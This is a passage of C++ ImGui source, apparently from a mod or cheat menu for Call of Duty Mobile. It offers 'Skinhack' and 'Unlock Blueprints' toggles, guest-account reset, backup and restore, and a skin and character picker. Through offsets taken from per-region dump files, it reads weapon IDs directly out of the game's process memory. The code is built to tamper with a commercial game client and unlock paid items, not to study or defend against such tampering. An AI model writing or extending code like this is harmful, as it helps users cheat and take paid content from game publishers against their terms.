                    ImGui::SetTooltip("%s", sBool["keyboard"] ? "Hide Virtual Keyboard" : "Show Virtual Keyboard");
                }
            } else {
                ImGui::BeginDisabled();
                ZetaButton("##ToggleKBBtn_Disabled", ICON_KEYBOARD, ImVec2(actionBtnWidth, 32.0f), IM_COL32(80, 85, 95, 255));
                ImGui::EndDisabled();
            }
            ImGui::Dummy(ImVec2(0.0f, 2.0f));
            if (sBool["InitializeSkin"]) {
                ImGui::Text("Scan requested, starting...");
            }
            { static int loggedLoad = -1; int curLoad = sBool["LoadAllSkin"] ? 1 : 0; if (curLoad != loggedLoad) { loggedLoad = curLoad; ; } }
            ImGui::Text("Load:%s Flags:%d%d%d%d items:%d chars:%d wid:%d", sBool["LoadAllSkin"] ? "ON" : "OFF",
                (int)loadskinhack, (int)loadCharacter, (int)loadFastChar, (int)loadFastSkin,
                (int)itemData.size(), (int)charData.size(), (int)m_WeaponID.load());
            if (scanRunning || scanPct > 0.0f) {
                char scanOverlay[32];
                if (scanPct >= 1.0f) strcpy(scanOverlay, "Done");
                else snprintf(scanOverlay, sizeof(scanOverlay), "%d%%", (int)(scanPct * 100.0f));
                ImGui::ProgressBar(scanPct, ImVec2(actionBtnWidth, 0.0f), scanOverlay);
                if (scanPct >= 1.0f) {
                    long long scanMs = g_LastScanMs.load();
                    int instTotal = (int)(weaponConfInstance.size() + weaponExtraInstance.size()
                        + itemResourceConfigInstance.size() + itemInventoryInstance.size()
                        + CharacterModelConfigInstance.size() + RoleConfConfigInstance.size()
                        + RoleSkinConfigInstance.size() + killEffectItemInstance.size()
                        + mythicArmorInstance.size() + mythicSightInstance.size());
                    ImGui::Text("Instances: %d (%.1fs)", instTotal, scanMs / 1000.0);
                    if (instTotal == 0) {
                        ImGui::TextColored(ImVec4(1.0f, 0.43f, 0.43f, 1.0f), "No offsets - check DUMP CACHE");
                    }
                    {
                        int widDbg = 0;
                        int vecDbg = 0;
                        unsigned int offDbg = 0;
                        int rawDbg = 0;
                        int okDbg = 0;
                        try { widDbg = (int)m_WeaponID.load(); } catch (...) {}
                        try {
                            auto snapDbg = LoadoutWeaponsweaponid.get_copy();
                            vecDbg = (int)snapDbg.size();
                            auto oitD = gOff.find("kbaseWeaponID");
                            if (oitD != gOff.end()) offDbg = (unsigned int)oitD->second;
                            if (!snapDbg.empty() && offDbg != 0) {
                                void* firstDbg = snapDbg.back();
                                okDbg = (firstDbg && Tools::IsPtrValid((void*)firstDbg)) ? 1 : 0;
                                if (okDbg) rawDbg = *(int*)((uintptr_t)firstDbg + offDbg);
                            }
                        } catch (...) {}

                        if (okDbg && rawDbg > 10000000 && rawDbg < 99999999 && widDbg != rawDbg) {
                            try { m_WeaponID.store(rawDbg); } catch (...) {}
                            try { isWeaponChanged.store(true); } catch (...) {}
                            widDbg = rawDbg;
                        }
                        if (widDbg != 0) { ImGui::Text("wid:%d vec:%d", widDbg, vecDbg); ImGui::Text("off:0x%X raw:%d ok:%d", offDbg, rawDbg, okDbg); }
                        else { ImGui::TextColored(ImVec4(1.0f, 0.43f, 0.43f, 1.0f), "wid:0 vec:%d", vecDbg); ImGui::Text("off:0x%X raw:%d ok:%d", offDbg, rawDbg, okDbg); }
                        {

                            std::string nm = "";
                            int sb = -1, act = -1, pq = 0;
                            std::string ph = "";
                            int pr = -1, pxb = 0, pxi = 0, pfwb = 0, pfwi = 0, pfrb = 0;
                            try { nm = pendingSkinName; } catch (...) {}
                            try { auto sbit = sBool.find(nm); if (sbit != sBool.end()) sb = sbit->second ? 1 : 0; } catch (...) {}
                            try { auto ait = sBool.find("Skin Activator"); if (ait != sBool.end()) act = ait->second ? 1 : 0; } catch (...) {}
                            try {
                                extern std::mutex pendingMutex;
                                extern std::vector<std::string> pendingWeaponSkins;
                                std::lock_guard<std::mutex> pl(pendingMutex); pq = (int)pendingWeaponSkins.size();
                            } catch (...) {}
                            try { ph = gProbeSkin; pr = gProbeRes; pxb = gProbeXb; pxi = gProbeXi; pfwb = gProbeFwB; pfwi = gProbeFwI; pfrb = gProbeFrB; } catch (...) {}
                            std::string sh = nm.size() > 24 ? nm.substr(0, 24) : nm;
                            std::string qh = ph.size() > 24 ? ph.substr(0, 24) : ph;
                            ImGui::Text("ap:%s sb:%d act:%d", sh.c_str(), sb, act);
                            if (pr >= 1) ImGui::Text("pb:%s r:%d xb:%d", qh.c_str(), pr, pxb);
                            else ImGui::TextColored(ImVec4(1.0f, 0.43f, 0.43f, 1.0f), "pb:%s r:%d xb:%d xi:%d", qh.c_str(), pr, pxb, pxi);
                            ImGui::Text("fw:%d/%d fr:%d pq:%d", pfwb, pfwi, pfrb, pq);
                        }
                    }
                }
            }
            ImGui::EndChild();
            ImGui::PopStyleVar();

            ImGui::NextColumn();

            ImGui::PushStyleVar(ImGuiStyleVar_ChildRounding, 4.0f);
            bool haveScanList = false;
            { std::lock_guard<std::mutex> lk(g_SkinListMutex); haveScanList = !g_SkinList.empty(); }

            if ((sBool["LoadAllSkin"] && loadskinhack && loadCharacter && loadFastChar && loadFastSkin) || haveScanList) {
                ImGui::BeginChild("ZetaSkinGridList", ImVec2(0, 0), true, ImGuiWindowFlags_AlwaysVerticalScrollbar);
                int shown = 0;
                const int limit = 200;
                const std::string& currentQuery = (currentSkinType == 1) ? searchQuery2 : searchQuery;
                std::string searchLower = ToLower(currentQuery);
                std::unordered_set<std::string> seenSkinNames;

                auto ProcessAndDrawChip = [&](const std::string& rawName, bool evaluationPassForOld) {
                    if (shown >= limit) return;
                    if (sBool["ShowFav"] && !localFavorites.count(rawName)) return;
                    if (!seenSkinNames.insert(rawName).second) return;
                    std::string nameLower = ToLower(rawName);
                    if (!searchLower.empty() && nameLower.find(searchLower) == std::string::npos) return;

                    std::string cleanNameForCheck = rawName;
                    if (cleanNameForCheck.size() > 3 && (
                        cleanNameForCheck.find(ICON_MYTHIC) != std::string::npos ||
                        cleanNameForCheck.find(ICON_LEGENDARY) != std::string::npos ||
                        cleanNameForCheck.find(ICON_EPIC) != std::string::npos))
                    {
                        cleanNameForCheck.erase(0, 3);
                    }

                    size_t sPos = cleanNameForCheck.find_first_not_of(" \t\r\n");
                    if (sPos != std::string::npos) {
                        size_t ePos = cleanNameForCheck.find_last_not_of(" \t\r\n");
                        cleanNameForCheck = cleanNameForCheck.substr(sPos, ePos - sPos + 1);
                    }

                    bool isNewItem = (serverKnownItems.count(cleanNameForCheck) == 0);
                    if (evaluationPassForOld && isNewItem) return;
                    if (!evaluationPassForOld && !isNewItem) return;

                    std::string displayName = rawName;
                    ImU32 rarityColor = IM_COL32_WHITE;
                    if (rawName.find(ICON_MYTHIC) != std::string::npos) rarityColor = IM_COL32(255, 50, 50, 255);
                    else if (rawName.find(ICON_LEGENDARY) != std::string::npos) rarityColor = IM_COL32(255, 215, 0, 255);
                    else if (rawName.find(ICON_EPIC) != std::string::npos) rarityColor = IM_COL32(180, 70, 255, 255);

                    if (displayName.size() > 3 && rarityColor != IM_COL32_WHITE) displayName.erase(0, 3);

                    size_t startPos = displayName.find_first_not_of(" \t\r\n");
                    if (startPos != std::string::npos) {
                        size_t endPos = displayName.find_last_not_of(" \t\r\n");
                        displayName = displayName.substr(startPos, endPos - startPos + 1);
                    }
                    if (displayName.empty()) displayName = "Common Skins";

                    bool isCurrentlyFav = (localFavorites.count(rawName) > 0);
                    if (isCurrentlyFav) displayName = ICON_STAR " " + displayName;
                    if (isNewItem) displayName += " [NEW]";

                    ImGui::PushStyleColor(ImGuiCol_Text, rarityColor);
                    if (OxChip(displayName.c_str(), &sBool[rawName], &isCurrentlyFav)) {
                        if (isCurrentlyFav != (localFavorites.count(rawName) > 0)) {
                            if (isCurrentlyFav) localFavorites.insert(rawName);
                            else localFavorites.erase(rawName);
                            SyncFavorites("save");
                        }

                        if (currentSkinType == 0) {
                            pendingSkinName = rawName; lastSelectedMythic = rawName; showConfigPopup = true; sBool[rawName] = false;
                        } else if (currentSkinType == 1) {
                            pendingSkinName = rawName; lastCharSelected = rawName; showConfigPopup = true; sBool[rawName] = false;
                        } else {
                            sBool["Skin Activator"] = true;
                        }
                    }
                    ImGui::PopStyleColor();
                    shown++;
                };

                auto LoopThroughData = [&](bool filterOld) {
                    if (currentSkinType == 0) {
                        { std::lock_guard<std::mutex> lk(g_SkinListMutex);
                            int widScan = (int)m_WeaponID.load();
                            for (const auto& kv : g_SkinList) {
                                if (widScan != 0 && kv.second.base != widScan) continue;
                                ProcessAndDrawChip(kv.second.name, filterOld);
                            } }
                        for (const auto& item : itemData) {
                            if (m_WeaponID == 0 || item.Item2Inventory[0] == m_WeaponID) ProcessAndDrawChip(item.itemName, filterOld);
                        }
                    } else if (currentSkinType == 1) {
                        for (const auto& character : charData) ProcessAndDrawChip(character.charName, filterOld);
                    }
                };

                ImGui::TextColored(ImVec4(1.0f, 0.65f, 0.0f, 1.0f), "[ NEW UPDATES ]");
                ImGui::Separator();
                LoopThroughData(false);

                ImGui::Dummy(ImVec2(0.0f, 10.0f));
                ImGui::TextDisabled("[ ALL SKINS ]");
                ImGui::Separator();
                LoopThroughData(true);
                ImGui::EndChild();
            } else {
                ImGui::BeginChild("ZetaListPlaceholder", ImVec2(0, 0), true);
                ImGui::PushStyleColor(ImGuiCol_Text, ImGui::GetStyle().Colors[ImGuiCol_TextDisabled]);
                ImGui::RenderTextClipped(ImVec2(0,0), ImGui::GetContentRegionAvail(), "Click the " ICON_DOWNLOAD " action icon to initialize database", NULL, NULL, ImVec2(0.5f, 0.5f));
                ImGui::PopStyleColor();
                ImGui::EndChild();
            }
            ImGui::PopStyleVar();
            ImGui::Columns(1);
            ImGui::PopStyleVar(2);
        }
        else if (tab == 5) {
            ImGui::BeginChild("BookmarksCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor,"FAVORITES");
            ImGui::Separator(); ImGui::Spacing();

            if (OxChip(sBool["ShowFav"] ? ICON_STAR" Unshow Favorites" : ICON_LIST" Show Favorites", &sBool["ShowFav"])) {
                if (sBool["ShowFav"] && !favoritesLoaded) {
                    SyncFavorites("load"); favoritesLoaded = true;
                }
            }

            ImGui::Separator(); ImGui::Spacing();

            if (sBool["ShowFav"]) {
                std::vector<std::string> currentFavs(localFavorites.begin(), localFavorites.end());
                for (auto const& rawName : currentFavs) {
                    if (!localFavorites.count(rawName)) continue;
                    bool tempFav = true;

                    if (OxChip(rawName.c_str(), &sBool[rawName], &tempFav)) {
                        if (!tempFav) {
                            localFavorites.erase(rawName); SyncFavorites("save");
                            ShowToast("Removed from Cloud Spool", 2.0f);
                        }
                        sBool["Skin Activator"] = true;
                    }
                }
            }
            ImGui::EndChild();
        }
        else if (tab == 6) {
            ImGui::Columns(2, "SettingsGrid", false);
            ImGui::SetColumnWidth(0, ImGui::GetWindowWidth() * 0.49f);
            ImGui::BeginChild("EnvironmentCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor, ICON_GEAR" SETTINGS");
            ImGui::Separator(); ImGui::Spacing();

            if (!LiteOn() || LiteHas("Skinhack")) {
            OxChip(ICON_UNLOCK" Unlock Blueprints", &sBool["SkinUnlock"]);
            } else {
            ImGui::TextDisabled("LITE: Skinhack not selected (CUSTOMIZE LITE).");
            }
            OxChip(ICON_UNLOCK" Show Blueprint Chars", &sBool["ShowChars"]);
            OxChip(ICON_UNLOCK" Legendary Snowboard", &sBool["legsnowb"]);
            OxChip(ICON_EYE_SLASH" Hide Floating Icon", &sBool["Hide ICON"]);
            OxSelector(ICON_MICROCHIP" Adjust Fps", &sInt["#AdjustFps"], {"0","60","90","120","200","500","1000"});
            ImGui::EndChild();

            ImGui::NextColumn();
            ImGui::BeginChild("AccountToolsCard", ImVec2(0, -1), true);
            ImGui::TextColored(rebColor, ICON_USER_SHIELD" ACCOUNT & TOOLS");
            ImGui::Separator(); ImGui::Spacing();
            OxChip(ICON_USER_XMARK" Reset Guest", &sBool["Reset Guest"]);
            OxChip(ICON_DOWNLOAD" Backup Guest", &sBool["Backup"]);
            OxChip(ICON_UPLOAD" Restore Guest", &sBool["Restore"]);
            OxChip(ICON_TRASH_CAN" Clear Key", &sBool["Clear Key"]);
            OxChip(ICON_EYE" Disable Kill", &sBool["killbullettrace"]);
            OxChip(ICON_EYE" Random Kill", &sBool["RandomKillEffect"]);
            ImGui::Spacing(); ImGui::Separator(); ImGui::Spacing();
            ImGui::TextColored(rebColor,"DUMP CACHE");
            {
                std::string dumpDir = GetFilesDirPath();
                std::string dumpJson;
                if (dumpDir.find("com.garena.game.codm") != std::string::npos) dumpJson = "Garena.json";
                else if (dumpDir.find("com.tencent.tmgp.kr.codm") != std::string::npos) dumpJson = "Korea.json";
                else if (dumpDir.find("com.vng.codmvn") != std::string::npos) dumpJson = "Vng.json";
                else if (dumpDir.find("com.activision.callofduty.shooter") != std::string::npos) dumpJson = "Global.json";
                if (!dumpJson.empty()) {
                    std::string dumpFull = NormDir(GetCacheDir()) + dumpJson;
                    struct stat dumpSt; memset(&dumpSt, 0, sizeof(dumpSt));
                    if (stat(dumpFull.c_str(), &dumpSt) == 0 && dumpSt.st_size > 0) {
                        double dumpMB = (double)dumpSt.st_size / (1024.0 * 1024.0);
                        ImGui::Text("%s : %.2f MB", dumpJson.c_str(), dumpMB);
                    } else {
                        ImGui::TextColored(ImVec4(1.0f, 0.43f, 0.43f, 1.0f), "%s : not in cache", dumpJson.c_str());
                    }
                } else {
                    ImGui::TextColored(ImVec4(1.0f, 0.43f, 0.43f, 1.0f), "dump: unknown game dir");
                }
            }

            ImGui::EndChild();
            ImGui::Columns(1);
        }
        else if (tab == 8) {
            DrawScreenshotMenu();
        }
        else if (tab == 9) {
            LiteMenuInitOnce();
            if (!LiteOn() || LiteHas("SaveLoad")) {
            RenderCloudMenu();
            } else {
            ImGui::TextColored(ImVec4(1.0f, 0.66f, 0.30f, 1.0f), "LITE MODE: Save/Load is not selected.");
            ImGui::TextDisabled("Enable it in CUSTOMIZE LITE (Settings tab) or switch to FULL.");
            }
        }

        ImGui::EndChild();
        ImGui::PopStyleVar();
        ImGui::End();

        ImGui::PopStyleColor(6);
        ImGui::PopStyleVar(3);

        // (radial wheel nav now rendered behind window above)
    }

    if (showConfigPopup) {
        ImGui::SetNextWindowSize(ImVec2(750.0f, 480.0f), ImGuiCond_Always);
        ImGuiWindowFlags flags = ImGuiWindowFlags_NoCollapse | ImGuiWindowFlags_NoResize | ImGuiWindowFlags_NoTitleBar;

        ImU32 COLOR_NEON_CYAN  = IM_COL32(80, 220, 255, 255);   // cyan sparks
        ImU32 COLOR_NEON_PINK  = IM_COL32(255, 140, 40, 255);   // portal orange
        ImU32 COLOR_DARK_PANEL = IM_COL32(12, 8, 24, 252);       // cosmic
        ImU32 COLOR_SUB_BG     = IM_COL32(20, 12, 40, 255);      // cosmic
        ImU32 COLOR_GRAY_BTN   = IM_COL32(40, 20, 60, 255);      // cosmic
        ImU32 COLOR_GREEN_TEXT = IM_COL32(80, 220, 255, 255);    // cyan

        ImGui::PushStyleColor(ImGuiCol_WindowBg, COLOR_DARK_PANEL);
        ImGui::PushStyleColor(ImGuiCol_Border, COLOR_NEON_CYAN);
        ImGui::PushStyleVar(ImGuiStyleVar_WindowBorderSize, 1.5f);
        ImGui::PushStyleVar(ImGuiStyleVar_WindowRounding, 8.0f);

        if (ImGui::Begin("##CleanCyberPopup", &showConfigPopup, flags)) {
            ImDrawList* drawList = ImGui::GetWindowDrawList();
            ImVec2 winPos = ImGui::GetWindowPos(); ImVec2 winSize = ImGui::GetWindowSize();

            drawList->AddLine(winPos, ImVec2(winPos.x + winSize.x, winPos.y), COLOR_NEON_PINK, 2.0f);
            ImGui::SetCursorPos(ImVec2(16.0f, 12.0f));
            ImGui::TextColored(ImVec4(0.95f, 0.75f, 0.28f, 1.0f), "CUSTOMIZE: %s", pendingSkinName.c_str());

            ImGui::SameLine(ImGui::GetWindowWidth() - 36.0f);
            ImGui::SetCursorPosY(10.0f);
            if (ZetaButton("##ClosePopupX", "X", ImVec2(22.0f, 20.0f), IM_COL32(200, 50, 50, 200))) {
                showConfigPopup = false;
            }

            ImGui::SetCursorPosY(40.0f);
            ImGui::Separator(); ImGui::Spacing();
            float popupWidth = ImGui::GetContentRegionAvail().x;
            float bottomBarHeight = 45.0f;

            if (currentSkinType == 0) {
                ImGui::Columns(2, "PopupContentSplit", false);
                ImGui::SetColumnWidth(0, popupWidth * 0.50f);
                ImGui::SetColumnWidth(1, popupWidth * 0.50f);

                ImGui::PushStyleColor(ImGuiCol_ChildBg, COLOR_SUB_BG);
                ImGui::BeginChild("PopupLeftLevels", ImVec2(0, -bottomBarHeight), true);
                ImGui::TextDisabled("WEAPON UPGRADES");
                ImGui::Separator(); ImGui::Dummy(ImVec2(0.0f, 6.0f));

                float buttonWidth = (ImGui::GetContentRegionAvail().x - 12.0f) / 3.0f;
                ImGui::Text("Sight Level:"); ImGui::Dummy(ImVec2(0.0f, 2.0f));
                auto DrawNode = [&](const char* label, int level, int* var, const char* id) {
                    bool active = (*var == level);
                    ImU32 col = active ? COLOR_NEON_CYAN : COLOR_GRAY_BTN;
                    if (ZetaButton(id, label, ImVec2(buttonWidth, 26.0f), col)) { *var = level; }
                };
                DrawNode("I", 1, &selectedSightLevel, "##PopS1"); ImGui::SameLine(0, 6.0f);
                DrawNode("II", 2, &selectedSightLevel, "##PopS2"); ImGui::SameLine(0, 6.0f);
                DrawNode("III", 3, &selectedSightLevel, "##PopS3");

                ImGui::Dummy(ImVec2(0.0f, 16.0f));
                ImGui::Text("Evolution Armor:"); ImGui::Dummy(ImVec2(0.0f, 2.0f));
                DrawNode("Lv1", 1, &selectedArmorLevel, "##PopE1"); ImGui::SameLine(0, 6.0f);
                DrawNode("Lv3", 2, &selectedArmorLevel, "##PopE3"); ImGui::SameLine(0, 6.0f);
                DrawNode("MAX", 3, &selectedArmorLevel, "##PopEMax");
                ImGui::EndChild();
                ImGui::PopStyleColor();

                ImGui::NextColumn();

                ImGui::PushStyleColor(ImGuiCol_ChildBg, COLOR_SUB_BG);
                ImGui::BeginChild("PopupRightCamos", ImVec2(0, -bottomBarHeight), true, ImGuiWindowFlags_AlwaysVerticalScrollbar);
                ImGui::TextDisabled("SELECT CAMOUFLAGE");
                ImGui::Separator(); ImGui::Dummy(ImVec2(0.0f, 4.0f));

                if (!WeaponCams.empty()) {
                    for (const auto& camo : WeaponCams) {
                        bool isCurrentlyFav = (localFavorites.count(camo.name) > 0);
                        if (OxChip(camo.name.c_str(), &sBool[camo.name], &isCurrentlyFav)) {
                            if (isCurrentlyFav != (localFavorites.count(camo.name) > 0)) {
                                if (isCurrentlyFav) localFavorites.insert(camo.name);
                                else localFavorites.erase(camo.name);
                                SyncFavorites("save");
                            }
                        }
                    }
                } else {
                    ImGui::TextDisabled("No camos found in database.");
                }
                ImGui::EndChild();
                ImGui::PopStyleColor();
                ImGui::Columns(1);
            }
            else if (currentSkinType == 1) {
                ImGui::PushStyleColor(ImGuiCol_ChildBg, COLOR_SUB_BG);
                ImGui::BeginChild("PopupFullHeroZone", ImVec2(0, -bottomBarHeight), true, ImGuiWindowFlags_AlwaysVerticalScrollbar);
                ImGui::TextDisabled("AVAILABLE TARGET MODELS");
                ImGui::Separator(); ImGui::Dummy(ImVec2(0.0f, 4.0f));

                {
                    size_t liveN = 0;
                    try { liveN = getCterID.size(); } catch (...) {}
                    if (liveN == 0) {
                        ImGui::TextColored(ImVec4(1.0f, 0.43f, 0.43f, 1.0f), "No live targets - open SOLDIERS tab in-game first.");
                        try { std::string dd = GetLiveDetectDiag(); ImGui::TextDisabled(dd.c_str()); } catch (...) {}
                    } else {
                        char cntBuf[64];
                        snprintf(cntBuf, sizeof(cntBuf), "Live targets: %d", (int)liveN);
                        ImGui::TextDisabled(cntBuf);
                    }
                }

                static char targetQuery[64] = "";
                ImGui::InputText("##TargetSearch", targetQuery, sizeof(targetQuery));
                std::string targetLower = ToLower(targetQuery);
                int targetShown = 0;
                const int targetLimit = 200;

                int viewedT1 = 0, viewedT3 = 0, viewedRole = 0;
                std::string viewedName;
                bool haveViewed = false;
                try { haveViewed = GetViewedSoldierTarget(viewedT1, viewedT3, viewedRole, viewedName); } catch (...) { haveViewed = false; }
                if (haveViewed && viewedT1 == 0) haveViewed = false;
                if (haveViewed) {
                    char vwBuf[128];
                    const char* vwName = viewedName.empty() ? "current soldier" : viewedName.c_str();
                    snprintf(vwBuf, sizeof(vwBuf), "Viewing: %s", vwName);
                    ImGui::TextColored(ImVec4(0.0f, 0.85f, 1.0f, 1.0f), vwBuf);
                    { static bool vwLogged = false; if (!vwLogged) { vwLogged = true;  } }
                }

                { static bool dgLogged = false; if (!dgLogged) { dgLogged = true; try { std::string dd = GetLiveDetectDiag(); ; } catch (...) {} } }

                bool showAll = false;
                try { showAll = (!haveViewed && getCterID.empty()); } catch (...) { showAll = true; }
                if (showAll) ImGui::TextColored(ImVec4(1.0f, 0.65f, 0.0f, 1.0f), "Unfiltered - live detect unavailable.");

                for (const auto& getchar : charData) {
                    if (targetShown >= targetLimit) break;
                    if (getchar.charModel.size() > 13) {
                        int offlineBaseID = getchar.charModel[12];
                        int offlineAss2 = getchar.charModel[13];

                        if (haveViewed && offlineBaseID != viewedT1) continue;
                        auto it = getCterID.find(offlineBaseID);
                        bool chipLive = (it != getCterID.end() && it->second.ass2 == offlineAss2 && it->second.ass1 == offlineBaseID);

                        if (!haveViewed && !chipLive && !showAll) continue;
                            if (!targetLower.empty()) {
                                std::string nmLower = ToLower(getchar.charName);
                                if (nmLower.find(targetLower) == std::string::npos) continue;
                            }
                            bool isCurrentlySelected = false;
                            try {
                                if (chipLive) isCurrentlySelected = (CassetID == it->second.assetID && CgoodID == it->second.goodID);
                                else if (haveViewed) isCurrentlySelected = (CassetID == viewedT1 && CgoodID == viewedRole);
                                else isCurrentlySelected = (CassetID == offlineBaseID);
                            } catch (...) {}
                            if (isCurrentlySelected) ImGui::PushStyleColor(ImGuiCol_Text, COLOR_GREEN_TEXT);

                            if (OxChip(getchar.charName.c_str(), &sBool[getchar.charName])) {
                                if (chipLive) { CassetID = it->second.assetID; CgoodID = it->second.goodID; }
                                else if (haveViewed) { CassetID = viewedT1; CgoodID = viewedRole; }
                                else { CassetID = offlineBaseID; CgoodID = 0; }
                            }
                            if (isCurrentlySelected) ImGui::PopStyleColor();
                            targetShown++;
                    }
                }
                if (targetShown >= targetLimit) ImGui::TextDisabled("Showing first 200 - type to filter.");
                ImGui::EndChild();
                ImGui::PopStyleColor();
            }

            ImGui::Columns(1);
            ImVec2 footerLinePos = ImGui::GetCursorScreenPos();
            drawList->AddLine(ImVec2(winPos.x + 12.0f, footerLinePos.y + 4.0f), ImVec2(winPos.x + winSize.x - 12.0f, footerLinePos.y + 4.0f), IM_COL32(45, 50, 65, 255), 1.0f);

            ImGui::SetCursorPosY(ImGui::GetWindowHeight() - 40.0f);
            ImGui::SetCursorPosX(16.0f);
            if (ZetaButton("##PopupSkipBtn", "Skip", ImVec2(130.0f, 28.0f), COLOR_GRAY_BTN)) {
                sBool[pendingSkinName] = true; sBool["Skin Activator"] = true; showConfigPopup = false; try { if (currentSkinType == 1) OnSelectCharacterSkin(pendingSkinName); else if (currentSkinType == 0) OnSelectWeaponSkin(pendingSkinName); } catch (...) {}
            }
            ImGui::SameLine();
            ImGui::SetCursorPosX(ImGui::GetWindowWidth() - 126.0f);
            if (ZetaButton("##PopupDoneBtn", "Execute", ImVec2(130.0f, 28.0f), COLOR_NEON_CYAN)) {
                sBool[pendingSkinName] = true; sBool["Skin Activator"] = true; showConfigPopup = false; try { if (currentSkinType == 1) OnSelectCharacterSkin(pendingSkinName); else if (currentSkinType == 0) OnSelectWeaponSkin(pendingSkinName); } catch (...) {}
            }
            ImGui::End();
        }
        ImGui::PopStyleVar(2);
        ImGui::PopStyleColor(2);
    }

    if (tab == 4 && sBool["keyboard"] && sBool["LoadAllSkin"]) {
        ImVec2 wPos = ImGui::GetWindowPos();
        ImVec2 wSize = ImGui::GetWindowSize();
        if (currentSkinType == 0 || currentSkinType == 1)
            KeyboardWindow(searchQuery,  true, wPos, wSize);
        else if (currentSkinType == 2)
            KeyboardWindow(searchQuery2, true, wPos, wSize);
    }
}

